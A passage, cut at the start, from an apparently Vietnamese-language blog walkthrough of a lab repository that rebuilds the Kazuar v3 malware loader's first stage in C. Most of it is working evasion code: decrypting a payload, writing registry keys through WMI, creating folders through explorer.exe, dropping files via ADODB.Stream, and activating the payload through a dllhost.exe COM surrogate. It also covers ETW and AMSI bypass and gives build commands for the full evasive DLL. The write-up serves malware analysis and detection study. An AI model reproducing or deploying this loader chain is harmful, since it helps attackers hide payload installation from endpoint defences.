BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0);
BCryptFinishHash(hHash, pKey, 32, 0); // 32-byte AES-256 key

BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_MD5_ALGORITHM, NULL, 0);
BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0);
BCryptFinishHash(hHash, pIV, 16, 0);  // 16-byte IV

// Giải mã AES-256-CBC bằng Windows CNG
BCryptOpenAlgorithmProvider(&hAes, BCRYPT_AES_ALGORITHM, NULL, 0);
BCryptSetProperty(hAes, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                  sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
BCryptGenerateSymmetricKey(hAes, &hKey, NULL, 0, key, 32, 0);
BCryptDecrypt(hKey, pEncrypted, cbFile, NULL, ivCopy, 16, *ppDecrypted,
              cbPlaintext, pcbDecrypted, BCRYPT_BLOCK_PADDING);
```

**Code Flow Summary (`src/decrypt_payload.c`):** (1) Băm seed để suy xuất Key & IV -> (2) Cấu hình AES-256-CBC và giải mã 2 pha qua Windows CNG.

* **Block 1 (Key Derivation with `SHA-256` & `MD5`)**: Hai khối `BCryptOpenAlgorithmProvider` đầu tiên lần lượt băm chuỗi seed `"2337973361"` ra 32 bytes AES-256 key (`SHA-256`) và 16 bytes IV (`MD5`), loại bỏ hoàn toàn phụ thuộc thư viện ngoài.
* **Block 2 (Two-Pass `BCryptDecrypt`)**: Sau khi đặt `BCRYPT_CHAIN_MODE_CBC`, `BCryptDecrypt` được gọi 2 lần: lần 1 truyền `pbOutput = NULL` để lấy kích thước `cbPlaintext` cần cấp phát trên heap, trước lần 2 phải nạp lại `ivCopy` vì chế độ CBC làm thay đổi buffer IV trong quá trình giải mã.

### Step 5: WMI Registry: Copy `ADODB.Stream` to `HKCU` (`src/wmi_registry.c`)

Bình thường, COM class `ADODB.Stream` (`{00000566-0000-0010-8000-00AA006D2EA4}`) chỉ được đăng ký ở hive hệ thống `HKEY_CLASSES_ROOT` (`HKLM`), hoàn toàn không có trong `HKEY_CURRENT_USER` (`HKCU`). Tuy nhiên, Windows COM lại có quy tắc luôn tìm kiếm cấu hình trong `HKCU` trước rồi mới tới `HKLM`. Tận dụng đặc điểm này, Kazuar v3 chủ động nhân bản đăng ký `ADODB.Stream` sang `HKCU\Software\Classes\CLSID` để quá trình khởi tạo đối tượng ở bước sau không chạm vào các khóa hệ thống thường bị EDR canh gác.

Thay vì tự gọi các hàm Registry truyền thống như `RegCreateKeyExW` hay `RegSetValueExW`, `CopyADODBStreamRegistration()` nhờ dịch vụ WMI làm hộ thông qua class `StdRegProv`. Code khởi tạo `CLSID_WbemLocator` kèm một đối tượng `CLSID_WbemContext` có gắn sẵn hai cờ `__ProviderArchitecture = 64` và `__RequiredArchitecture = 64` để ép WMI thao tác đúng trên nhánh Registry 64-bit thật, tránh bị [[WOW64 Registry Redirector::cơ chế tự động chuyển hướng truy cập Registry của process 32-bit sang nhánh Wow6432Node trên Windows 64-bit]] can thiệp. Sau khi kết nối vào namespace `ROOT\DEFAULT` và cấp quyền mạo danh qua `CoSetProxyBlanket`, mọi lệnh `CreateKey` và `SetStringValue` đều được thực thi bởi `[[wmiprvse.exe::WMI Provider Host, process hệ thống chịu trách nhiệm thực thi các yêu cầu WMI như đọc/ghi Registry qua StdRegProv]]`, giúp `hpbprndi.exe` đứng ngoài hoàn toàn các log ghi Registry.

```c
// src/wmi_registry.c: Ép WMI chạy ở chế độ 64-bit và ghi Registry qua StdRegProv
CoCreateInstance(&CLSID_WbemLocator, NULL, CLSCTX_INPROC_SERVER, &IID_IWbemLocator, (LPVOID*)&pLoc);
CoCreateInstance(&CLSID_WbemContext, NULL, CLSCTX_INPROC_SERVER, &IID_IWbemContext, (LPVOID*)&pCtx);

VARIANT vArch; vArch.vt = VT_I4; vArch.lVal = 64;
pCtx->lpVtbl->SetValue(pCtx, L"__ProviderArchitecture", 0, &vArch); // Tránh WOW64 Redirector
pCtx->lpVtbl->SetValue(pCtx, L"__RequiredArchitecture", 0, &vArch);

pLoc->lpVtbl->ConnectServer(pLoc, bstrNamespace, NULL, NULL, NULL, 0, NULL, pCtx, &pSvc);
CoSetProxyBlanket((IUnknown*)pSvc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, NULL,
                  RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE);

// Tạo key ADODB.Stream trong HKCU (0x80000001) dưới danh nghĩa wmiprvse.exe
WmiCreateKey(pSvc, HKCU, L"Software\\Classes\\CLSID\\{00000566-0000-0010-8000-00AA006D2EA4}\\InprocServer32");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"", L"msado15.dll");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"ThreadingModel", L"Both");
```

**Code Flow Summary (`src/wmi_registry.c`):** (1) Tạo context WMI 64-bit và cấp quyền impersonate -> (2) Gọi `StdRegProv` ghi khóa vào `HKCU`.

* **Block 1 (Force 64-bit View & Proxy Security)**: `CLSID_WbemContext` gán `__ProviderArchitecture = 64` và `__RequiredArchitecture = 64` để buộc WMI dùng provider 64-bit thật, tránh `Wow6432Node`. Sau đó, `CoSetProxyBlanket` với `RPC_C_IMP_LEVEL_IMPERSONATE` cấp quyền cho `wmiprvse.exe` thay mặt user hiện tại ghi vào `HKCU` (nếu thiếu sẽ lỗi `ACCESS_DENIED`).
* **Block 2 (Write Registry via `StdRegProv`)**: `WmiCreateKey` và `WmiSetStringValue` gọi `ExecMethod` với `hDefKey = 0x80000001` (`HKCU`), giúp toàn bộ hành vi ghi Registry trên telemetry xuất phát từ `wmiprvse.exe`.

<img src="/assets/images/blogs/kazuar/ref_com_adodb_stream_replication.png" alt="WMI ADODB.Stream Registration Replication HKCR to HKCU (r136a1.dev)" style="width: 100%;">

### Step 6: Shell COM Folder Creation (`src/com_folder.c`)

Để tạo thư mục đích `C:\ProgramData\WindowsSupport\Packages\Drivers` chứa Stage 2 assembly mà không gọi `CreateDirectoryW` trực tiếp từ `hpbprndi.exe`, `CreateFolderViaCOM()` tích hợp POC `ShellWindowComFolderCreate`:

<img src="/assets/images/blogs/kazuar/img_04.png" alt="COM Abuse: Folder Creation via explorer.exe (com_folder.c)" style="width: 100%;">

Code gọi `CoCreateInstance(&CLSID_ShellWindows, NULL, CLSCTX_LOCAL_SERVER, &IID_IShellWindows, &pSW)` để kết nối tới [[Out-of-Process COM Server::COM Server chạy trong một process riêng biệt (ví dụ explorer.exe) và giao tiếp với client thông qua LRPC]] nằm bên trong `explorer.exe`. Sau đó dùng `IDispatch` (`GetIDsOfNames` + `Invoke`) đi qua chuỗi `Item(0)` -> `.Document` -> `.Application` -> `.NameSpace(...)` -> `.NewFolder(...)`. Mọi lời gọi được đóng gói qua [[LRPC::Lightweight Remote Procedure Call, cơ chế RPC nội bộ trên cùng một máy Windows]], khiến `explorer.exe` là process trực tiếp tạo thư mục trên đĩa (chuyển đổi [[process attribution::việc hệ điều hành/EDR gắn nhãn nguồn gốc hành động cho một process cụ thể]]).

```c
// src/com_folder.c: Đi qua chuỗi IDispatch để explorer.exe tạo thư mục qua LRPC
CoInitialize(NULL);
CoCreateInstance(&CLSID_ShellWindows, NULL, CLSCTX_LOCAL_SERVER, &IID_IShellWindows, (LPVOID*)&pSW);

VARIANT vIdx; vIdx.vt = VT_I4; vIdx.lVal = 0;
DispatchGet((IDispatch*)pSW, L"Item", &vIdx, 1, &vExp);       // Lấy cửa sổ Shell đầu tiên
DispatchGet(vExp.pdispVal, L"Document", NULL, 0, &vDoc);       // -> Document
DispatchGet(vDoc.pdispVal, L"Application", NULL, 0, &vApp);    // -> ShellDispatch

VARIANT vPath; vPath.vt = VT_BSTR; vPath.bstrVal = SysAllocString(wszNamespace);
DispatchGet(vApp.pdispVal, L"NameSpace", &vPath, 1, &vFolder); // -> Folder("C:\\ProgramData...")

// Gọi NewFolder(wszFolderName): explorer.exe trực tiếp tạo thư mục trên đĩa
VARIANT vName; vName.vt = VT_BSTR; vName.bstrVal = SysAllocString(wszFolderName);
vFolder.pdispVal->lpVtbl->GetIDsOfNames(vFolder.pdispVal, &IID_NULL, &szMember, 1, LOCALE_USER_DEFAULT, &dispid);
vFolder.pdispVal->lpVtbl->Invoke(vFolder.pdispVal, dispid, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &p, NULL, NULL, NULL);
```

**Code Breakdown (`src/com_folder.c`):**
* **Block 1 (Out-of-Process Connect via `CLSCTX_LOCAL_SERVER`)**: `CoCreateInstance` khởi tạo `CLSID_ShellWindows` với cờ `CLSCTX_LOCAL_SERVER`, trả về một `proxy` giao tiếp qua `LRPC` sang `explorer.exe`.
* **Block 2 (`IDispatch` Chain & `NewFolder`)**: Vì dùng late binding, hàm `DispatchGet` lần lượt gọi `GetIDsOfNames` để lấy `DISPID` rồi gọi `Invoke` qua chuỗi `Item(0) -> Document -> Application -> NameSpace -> NewFolder`. Các chuỗi đường dẫn được cấp phát dạng `BSTR` (`SysAllocString`) để COM marshal sang `explorer.exe`.

### Step 7: ADODB.Stream File Write (`src/adodb_stream.c`)

Sau khi đã có đăng ký `ADODB.Stream` trong `HKCU` và thư mục đích do `explorer.exe` tạo ra, Kazuar v3 cần ghi file `.NET` assembly `jtjdypzmb.yqg` xuống đĩa nhưng lại muốn tránh xa các API file I/O quen thuộc như `CreateFileW` hay `WriteFile` (vốn luôn nằm trong tầm ngắm hook của EDR). Giải pháp của nó là khởi tạo đối tượng COM `ADODB.Stream` (`{00000566-0000-0010-8000-00AA006D2EA4}`) và điều khiển nó qua interface [[IDispatch::interface COM cho phép gọi phương thức và truy cập thuộc tính động theo tên thông qua GetIDsOfNames và Invoke]].

Trong `WriteFileViaADODB()`, code lần lượt cấu hình thuộc tính `Type = 1` (`adTypeBinary`, báo cho stream biết dữ liệu sắp ghi là byte nhị phân thô) và `Mode = 3` (`adModeReadWrite`), rồi gọi `Open()` để mở vùng đệm trong bộ nhớ. Tiếp theo, vì `IDispatch::Invoke` không nhận trực tiếp con trỏ mảng byte C thông thường, dữ liệu payload phải được đóng gói vào một [[SAFEARRAY::cấu trúc mảng an toàn của COM/OLE chứa metadata kích thước và kiểu phần tử để truyền qua boundary của IDispatch]] (`VT_UI1`) bọc bên trong kiểu [[VARIANT::kiểu dữ liệu vạn năng trong COM (union kèm trường vt) có thể chứa số nguyên, chuỗi BSTR, con trỏ object hoặc SAFEARRAY]] rồi truyền vào phương thức `Write()`. Cuối cùng, lời gọi `SaveToFile(..., 2)` (`adSaveCreateOverWrite = 2`) và `Close()` sẽ tự động đẩy toàn bộ payload xuống file `C:\ProgramData\WindowsSupport\Packages\Drivers\jtjdypzmb.yqg` thông qua cơ chế nội bộ của `msado15.dll`.

<img src="/assets/images/blogs/kazuar/img_08.png" alt="Structs &amp; Registry Layout: WMI 64-bit, HKCU &amp; SAFEARRAY" style="width: 100%;">

```c
// src/adodb_stream.c: Ghi payload nhị phân qua ADODB.Stream thay cho CreateFileW/WriteFile
CLSIDFromString(L"{00000566-0000-0010-8000-00AA006D2EA4}", &clsidStream);
CoCreateInstance(&clsidStream, NULL, CLSCTX_INPROC_SERVER, &IID_IDispatch, (LPVOID*)&pStream);

// 1. Thiết lập Type = 1 (adTypeBinary) và Mode = 3 (adModeReadWrite), rồi Open()
// 2. Đóng gói mảng byte vào SAFEARRAY (VT_UI1) để truyền qua IDispatch::Invoke("Write")
SAFEARRAYBOUND bound = { cbData, 0 };
SAFEARRAY* psa = SafeArrayCreate(VT_UI1, 1, &bound);
SafeArrayAccessData(psa, (void**)&pArrayData);
memcpy(pArrayData, pData, cbData);
SafeArrayUnaccessData(psa);

VARIANT vData; vData.vt = VT_ARRAY | VT_UI1; vData.parray = psa;
params = (DISPPARAMS){ &vData, NULL, 1, 0 };
pStream->lpVtbl->Invoke(pStream, dispidWrite, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &params, NULL, NULL, NULL);
SafeArrayDestroy(psa);

// 3. Lưu xuống đĩa với adSaveCreateOverWrite = 2 (lưu ý thứ tự args ngược trong IDispatch)
VARIANT args[2];
args[1].vt = VT_BSTR; args[1].bstrVal = SysAllocString(wszFilePath);
args[0].vt = VT_I4;   args[0].lVal = 2;
params = (DISPPARAMS){ args, NULL, 2, 0 };
pStream->lpVtbl->Invoke(pStream, dispidSave, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &params, NULL, NULL, NULL);
```

**Code Flow Summary (`src/adodb_stream.c`):** (1) Cấu hình stream nhị phân -> (2) Đóng gói byte vào `SAFEARRAY` và ghi vào stream -> (3) Gọi `SaveToFile` xuất xuống đĩa.

* **Block 1 (Pack Payload into `SAFEARRAY` + `VARIANT`)**: Do `IDispatch::Invoke` chỉ nhận kiểu OLE Automation, `SafeArrayCreate(VT_UI1, 1, &bound)` tạo mảng 1 chiều chứa byte thô, khóa vùng nhớ bằng `SafeArrayAccessData` để `memcpy` payload vào rồi bọc thành `VARIANT` (`VT_ARRAY | VT_UI1`) truyền cho `Write()`.
* **Block 2 (`SaveToFile` with Reversed `DISPPARAMS`)**: Khi gọi `SaveToFile(path, 2)`, mảng `args` trong `DISPPARAMS.rgvarg` đặt `args[1]` là đường dẫn và `args[0]` là cờ `2` (`adSaveCreateOverWrite`) vì COM Automation quy định tham số truyền vào `Invoke` phải xếp ngược từ phải sang trái.

<img src="/assets/images/blogs/kazuar/ref_com_file_creation.png" alt="ADODB.Stream File Creation (r136a1.dev)" style="width: 100%;">

### Step 8: WMI Registry (2nd Time): Registering 3 COM CLSIDs (`src/wmi_registry.c`)

Để chạy file `.NET` assembly `jtjdypzmb.yqg` vừa thả xuống đĩa, Kazuar v3 không gọi [[Regasm.exe::Assembly Registration Tool của .NET dùng để ghi các khóa CLSID/InprocServer32 khi expose .NET assembly ra COM]] (vì quá lộ liễu) mà tiếp tục dùng WMI `StdRegProv` (giống Step 5, chạy dưới danh nghĩa `wmiprvse.exe`) để tự tái tạo cấu trúc đăng ký COM-callable .NET assembly. Hàm `RegisterCOMClass()` ghi 3 khóa `CLSID` lấy từ mẫu thật (`{D6BCEDD7-8E53-4769-9826-24954C975AAC}`, `{045CE7DB-2160-4067-BB86-0D54E20FA95D}`, `{5806CA31-7A57-4125-AC69-4D597BD5FE38}`) vào `HKCU\Software\Classes\CLSID\<CLSID>\InprocServer32`, đặt giá trị mặc định của [[InprocServer32::subkey trong Registry chỉ định đường dẫn DLL sẽ được nạp để cung cấp implementation cho một COM CLSID]] là `[[mscoree.dll::thư viện lõi (COM shim) chịu trách nhiệm khởi tạo .NET CLR và nạp .NET assembly khi được kích hoạt qua COM]]`, kèm `ThreadingModel = Both`, `CodeBase = C:\ProgramData\WindowsSupport\Packages\Drivers\jtjdypzmb.yqg`, và `RuntimeVersion = v4.0.30319`.

<img src="/assets/images/blogs/kazuar/ref_com_objects_registration_creation.png" alt="WMI Registration of 3 COM CLSIDs (r136a1.dev)" style="width: 100%;">

```c
// src/wmi_registry.c: Đăng ký COM-callable .NET assembly qua WMI (thay cho Regasm.exe)
WmiCreateKey(pSvc, HKCU, wszInproc);
WmiSetStringValue(pSvc, HKCU, wszInproc, L"", L"mscoree.dll");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"ThreadingModel", L"Both");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"CodeBase", wszAssemblyPath);
WmiSetStringValue(pSvc, HKCU, wszInproc, L"RuntimeVersion", L"v4.0.30319");
```

**Code Breakdown (`RegisterCOMClass`):** Hàm tái tạo chính xác cấu trúc registry mà `Regasm.exe` thường tạo ra cho một .NET COM assembly, nhưng thực thi hoàn toàn thông qua `wmiprvse.exe` để tránh tạo process `Regasm.exe`.

### Step 9: CoCreateInstance: Stage 2 Handoff in `dllhost.exe` (`src/com_activate.c`)

Cuối cùng, `ActivateCOMClasses()` trong `src/com_activate.c` gọi `CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown, &pUnk)` cho từng `CLSID` vừa đăng ký ở Step 8. Trong mẫu Kazuar v3 thật, lời gọi này kích hoạt `mscoree.dll` nạp [[CLR::Common Language Runtime, môi trường thực thi quản lý bộ nhớ và JIT compile cho các ứng dụng .NET]] vào [[COM surrogate::process trung gian (dllhost.exe) dùng để host và chạy một In-Process COM DLL bên ngoài process gọi]] `dllhost.exe` và gọi hàm `EeseOleAscaUtcent` của Stage 2. Repo này dừng lại đúng tại điểm chuyển giao (`Stage 1 -> Stage 2 handoff`) để giữ an toàn khi thực thi và kiểm chứng trong lab.

```c
// src/com_activate.c: Kích hoạt 3 CLSID qua CoCreateInstance (mscoree.dll -> CLR -> dllhost.exe)
for (int i = 0; i < 3; i++) {
    CLSID clsid;
    CLSIDFromString(g_wszKazuarCLSIDs[i], &clsid);
    IUnknown* pUnk = NULL;
    HRESULT hr = CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown, (LPVOID*)&pUnk);
    if (SUCCEEDED(hr) && pUnk) pUnk->lpVtbl->Release(pUnk);
}
```

**Code Breakdown (`ActivateCOMClasses`):** Vòng lặp chuyển đổi 3 chuỗi GUID (`KERNEL`, `BRIDGE`, `WORKER` trong mẫu gốc) thành `CLSID` bằng `CLSIDFromString`, rồi gọi `CoCreateInstance` với cờ `CLSCTX_LOCAL_SERVER`. Chính cờ này báo cho Windows không nạp `mscoree.dll` vào `hpbprndi.exe` mà khởi chạy `dllhost.exe` để host .NET CLR và thực thi Stage 2 tách biệt hoàn toàn.

<img src="/assets/images/blogs/kazuar/ref_com_surrogates.png" alt="COM Surrogate Execution via dllhost.exe (r136a1.dev)" style="width: 85%;">

### Step 10: Resume Threads & Normal Host Execution (`src/thread_suspend.c`)

Sau khi Stage 1 hoàn tất việc thiết lập và chuyển giao, toàn bộ các `thread` bị đóng băng từ Step 1 được đánh thức lại bằng `ResumeOtherThreads()` để process host `hpbprndi.exe` tiếp tục vận hành bình thường mà không bị treo. Lưu ý về mặt cài đặt trong `src/dllmain.c`: `ResumeOtherThreads()` được gọi ở nhãn `done:` ngay cuối `DllMain` (sau khi Step 3 đã gắn xong hook trả về của `LoadLibrary`), nhằm đảm bảo các `thread` khác hoạt động lại an toàn trước khi `LoadLibrary` quay về `hpbprndi.exe`.

```c
// src/thread_suspend.c: Mở đóng băng các thread đã lưu trong g_SuspendedThreads
void ResumeOtherThreads(void) {
    for (DWORD i = 0; i < g_SuspendedCount; i++) {
        if (g_SuspendedThreads[i]) {
            ResumeThread(g_SuspendedThreads[i]);
            CloseHandle(g_SuspendedThreads[i]);
        }
    }
    g_SuspendedCount = 0;
}
```

<img src="/assets/images/blogs/kazuar/img_05.png" alt="Kazuar v3 Stage 1 Core Payload Chain (ExecuteStage1Payload)" style="width: 100%;">

---

### Objects & APIs Reference

#### 1\. Process, Thread & Hardware Debug APIs

| API / Struct | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `CreateToolhelp32Snapshot`, `Thread32First`, `Thread32Next` | `kernel32.dll` / `tlhelp32.h` | Chụp snapshot (`TH32CS_SNAPTHREAD`) toàn bộ `thread` trên hệ thống để duyệt `THREADENTRY32`. | Liệt kê các `thread` cùng `PID` với `hpbprndi.exe` (`thread_suspend.c`). |
| `OpenThread`, `SuspendThread`, `ResumeThread` | `kernel32.dll` / `processthreadsapi.h` | Mở quyền `THREAD_SUSPEND_RESUME` để tạm dừng và khôi phục `thread` khác. | Đóng băng đa luồng tránh `race condition` khi sửa `DrX` hoặc ghi `trampoline`. |
| `AddVectoredExceptionHandler` | `kernel32.dll` / `errhandlingapi.h` | Đăng ký `VehHandler` với `First = 1` để chạy trước `SEH`. | Bắt ngoại lệ `EXCEPTION_SINGLE_STEP` (`0x80000004`) do hardware breakpoint phát sinh. |
| `GetThreadContext`, `CONTEXT_DEBUG_REGISTERS` | `kernel32.dll` / `winnt.h` | Đọc cấu trúc `CONTEXT` chứa các thanh ghi debug `Dr0`..`Dr7`. | Chuẩn bị địa chỉ `NtTraceControl` (`Dr0`), `AmsiScanBuffer` (`Dr1`) và cờ bật `Dr7`. |
| `NtContinue` | `ntdll.dll` | Native API nạp trực tiếp `CONTEXT` mới vào CPU mà không qua `SetThreadContext`. | Kích hoạt ngay hardware breakpoint trên CPU (`evasion_etw_amsi.c`). |

#### 2\. Stack Walk & Control Flow Redirection APIs

| API / Symbol | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `RtlCaptureContext` | `ntdll.dll` / `winnt.h` | Chụp `CONTEXT` hiện tại (thanh ghi `RIP`, `RSP`, `RBP`) làm điểm xuất phát. | Khởi tạo dữ liệu đầu vào cho `StackWalk64` (`control_flow.c`). |
| `SymInitialize`, `StackWalk64`, `SymFromAddr` | `dbghelp.dll` / `dbghelp.h` | Duyệt ngược từng `STACKFRAME64` và phân giải tên hàm từ địa chỉ trả về. | Tìm `return address` của `LoadLibraryA/W/ExA/ExW` trên call stack. |
| `VirtualProtect` | `kernel32.dll` / `memoryapi.h` | Đổi quyền trang nhớ tạm thời sang `PAGE_EXECUTE_READWRITE` (`0x40`). | Cho phép ghi đè `trampoline` 13 bytes (`MOV R10; CALL R10`) và gỡ hook sạch sẽ. |
| `TargetFunction` (`target.asm`) | `target.obj` (`ml64.exe`) | Nhánh 1 lấy địa chỉ `.text` (`call; pop rax`); nhánh 2 (`0x50 0x56`) gỡ hook và chạy payload. | Thoát khỏi `Loader Lock` khi `LoadLibrary` `RET` về caller. |

#### 3\. Cryptography & WMI Registry Objects

| API / Object | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `BCryptOpenAlgorithmProvider`, `BCryptHashData`, `BCryptDecrypt` | `bcrypt.dll` / `bcrypt.h` | Windows CNG suy xuất Key (`SHA-256`), IV (`MD5`) và giải mã `AES-256-CBC`. | Giải mã Stage 2 `.NET` assembly (`jtjdypzmb.yqg`) trong memory (`decrypt_payload.c`). |
| `CLSID_WbemLocator`, `IWbemServices::ExecMethod` | `wbemuuid.lib` / `wbemidl.h` | Kết nối WMI namespace `ROOT\DEFAULT` và gọi method trên `StdRegProv`. | Ủy quyền việc tạo khóa/ghi Registry sang `wmiprvse.exe` (`wmi_registry.c`). |
| `CLSID_WbemContext` | `wbemuuid.lib` / `wbemidl.h` | Đặt `__ProviderArchitecture = 64` và `__RequiredArchitecture = 64`. | Ép WMI đọc/ghi nhánh Registry 64-bit thật, bỏ qua WOW64 Redirector. |
| `CoSetProxyBlanket` | `ole32.dll` / `objbase.h` | Cấu hình `RPC_C_IMP_LEVEL_IMPERSONATE` cho proxy WMI. | Cấp quyền mạo danh để `StdRegProv` ghi vào `HKCU`. |

#### 4\. COM Shell, Stream & Activation Objects

| Object / Interface / API | DLL / CLSID | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `CoInitialize`, `CoCreateInstance` | `ole32.dll` / `objbase.h` | Khởi tạo COM apartment và tạo instance theo `CLSCTX_INPROC_SERVER` / `CLSCTX_LOCAL_SERVER`. | Kết nối in-process COM (`ADODB.Stream`) hoặc out-of-process COM (`explorer.exe`, `dllhost.exe`). |
| `CLSID_ShellWindows` (`IShellWindows`) | `explorer.exe` / `exdisp.h` | Đi qua `IDispatch`: `Item(0)` -> `.Document` -> `.Application` -> `.NameSpace` -> `.NewFolder`. | Tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers` dưới danh nghĩa `explorer.exe`. |
| `ADODB.Stream` | `msado15.dll` / `{00000566-...}` | Đặt `Type = 1`, `Mode = 3`, `Open()`, `Write(SAFEARRAY)`, `SaveToFile(..., 2)`, `Close()`. | Ghi `jtjdypzmb.yqg` xuống đĩa qua COM để tránh hook `CreateFileW`/`WriteFile`. |
| `InprocServer32` -> `mscoree.dll` | `mscoree.dll` / `dllhost.exe` | Đăng ký `CodeBase` + `RuntimeVersion = v4.0.30319`, kích hoạt `CoCreateInstance(CLSCTX_LOCAL_SERVER)`. | Nạp .NET CLR vào COM surrogate `dllhost.exe` (điểm handoff sang Stage 2). |

---

## Hands-on Lab: Building and Testing the Repo

### How `build.py` Works Under the Hood

Phiên bản `build.py` mới tách biệt rõ hai nhóm macro khi tự động sinh file `src/config.h`:

1. `CORE_FEATURES` **(luôn bật)**: Tự động `#define` cả 4 macro `ENABLE_WMI_REGISTRY`, `ENABLE_ADODB_WRITE`, `ENABLE_COM_ACTIVATE`, và `ENABLE_DECRYPT_PAYLOAD` vào `src/config.h` trong mọi lần build để đảm bảo toàn bộ chuỗi Stage 1 luôn hoạt động đồng bộ.
    
2. `EVASION_FEATURES` **(toggle theo CLI)**: Dựa trên `--etw`, `--amsi`, `--thread-sus`, `--com-folder`, `--cfr` (hoặc `--all`), script bật hoặc comment (`// #define ... [DISABLED]`) từng kỹ thuật evasion tương ứng.
    
3. **Tìm toolchain & compile có điều kiện**: `find_vcvars()` dùng `vswhere.exe` tìm `vcvarsall.bat` (`Microsoft.VisualStudio.Component.VC.Tools.x86.x64`). Sau đó `compile_dll()`:
    
    - Chỉ gọi `ml64.exe /nologo /c /Fo build/obj/target.obj src/target.asm` khi bật `--cfr`.
        
    - Biên dịch toàn bộ 10 file C (`dllmain.c`, `logger.c`, `evasion_etw_amsi.c`, `control_flow.c`, `com_folder.c`, `thread_suspend.c`, `wmi_registry.c`, `adodb_stream.c`, `com_activate.c`, `decrypt_payload.c`) bằng `cl.exe /nologo /O2 /W3 /LD`.
        
    - Luôn link các thư viện lõi `kernel32.lib`, `user32.lib`, `ole32.lib`, `oleaut32.lib`, `wbemuuid.lib`, `bcrypt.lib`; tự động thêm `dbghelp.lib` nếu bật `--cfr` và `amsi.lib` nếu bật `--amsi`, xuất ra `build/hpbprndiLOC.dll`.
        

### Build Commands

Tại thư mục gốc của repo (yêu cầu Visual Studio với workload *Desktop development with C++*):

```powershell
# 1. Xem danh sách evasion flags và core features
python build.py --list

# 2. Chỉ sinh src/config.h (tắt hết evasion, chỉ giữ core Stage 1) để kiểm tra cấu hình
python build.py --no-compile

# 3. Build DLL chỉ bật CFR + ETW + AMSI (tắt COM folder & thread suspend)
python build.py --cfr --etw --amsi

# 4. Build đầy đủ tất cả Core + 5 Evasion features vào build/hpbprndiLOC.dll
python build.py --all
```

### Theory-to-Lab Mapping

- **Quan sát** `wmiprvse.exe` **và** `explorer.exe` **trong Process Monitor**: Khi nạp `hpbprndiLOC.dll` (build với `--all`), hãy lọc theo `RegSetValue` và `CreateFile`: thao tác tạo key `HKCU\Software\Classes\CLSID\{00000566-...}` và 3 CLSID của Stage 2 sẽ xuất phát từ `wmiprvse.exe`, còn thao tác tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers` xuất phát từ `explorer.exe`.
    
- **Kiểm chứng** `ADODB.Stream` **vs** `CreateFile`: Đặt breakpoint hoặc theo dõi `OutputDebugString` qua DebugView để thấy `WriteFileViaADODB` ghi file `jtjdypzmb.yqg` qua `IDispatch::Invoke("SaveToFile")` sau khi `CopyADODBStreamRegistration()` hoàn tất.
    
- **Kiểm chứng** `Loader Lock` **vs** `CFR`: So sánh log khi build `--all` (tạo thư mục và ghi file chỉ chạy sau khi `DllMain` thoát và `LoadLibrary` quay về `target.asm`) với khi bỏ `--cfr` (`dllmain.c` chạy `ExecuteStage1Payload()` trực tiếp trong `DllMain`).
    

---

## Conclusion

Bằng cách ghép nối 3 POC evasion (`PatchlessEtwAndAmsiBypass`, `LoadLibraryControlFlowRedirection`, `ShellWindowComFolderCreate`) với toàn bộ chuỗi payload Stage 1 (`decrypt_payload.c`, `wmi_registry.c`, `adodb_stream.c`, `com_activate.c`), repo này cài đặt đầy đủ bức tranh kỹ thuật của Kazuar v3 Loader như bài phân tích trên `r136a1.dev`: ẩn mình khỏi `Loader Lock` bằng stack walk + 13-byte trampoline, né memory integrity check bằng `Dr0`/`Dr1` + `NtContinue`, và phân tán dấu vết Registry/Filesystem/Execution sang `wmiprvse.exe`, `explorer.exe`, và `dllhost.exe`.


